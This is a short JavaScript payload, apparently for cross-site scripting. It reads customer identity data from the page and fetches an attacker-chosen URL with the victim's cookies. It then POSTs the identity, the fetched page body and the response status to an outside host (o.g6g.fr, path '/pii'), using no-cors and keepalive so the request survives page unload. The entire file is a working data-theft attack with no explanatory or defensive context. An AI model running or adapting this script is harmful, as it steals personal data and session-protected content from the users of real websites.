const q    = new URLSearchParams(location.search);
const PAGE = q.get('page') || '';
const OOB  = q.get('oob')  || 'https://o.g6g.fr/';

(async () => {
    const el = document.querySelector('#customerData');
    const identity = el ? decodeURIComponent(el.getAttribute('data-customer-data') || '') : '';

    let page = '', status = '';
    try {
        const r = await fetch(PAGE, { credentials: 'include', cache: 'no-store' });
        status = r.status + ' / ' + r.headers.get('content-type');
        page = await r.text();
    } catch (e) {
        status = 'fetch failed';
        page = String(e);
    }

    fetch(OOB + '/pii', { method: 'POST', mode: 'no-cors', keepalive: true,
        body: JSON.stringify({ from: location.href, page: PAGE, status, identity, body: page }) });
})();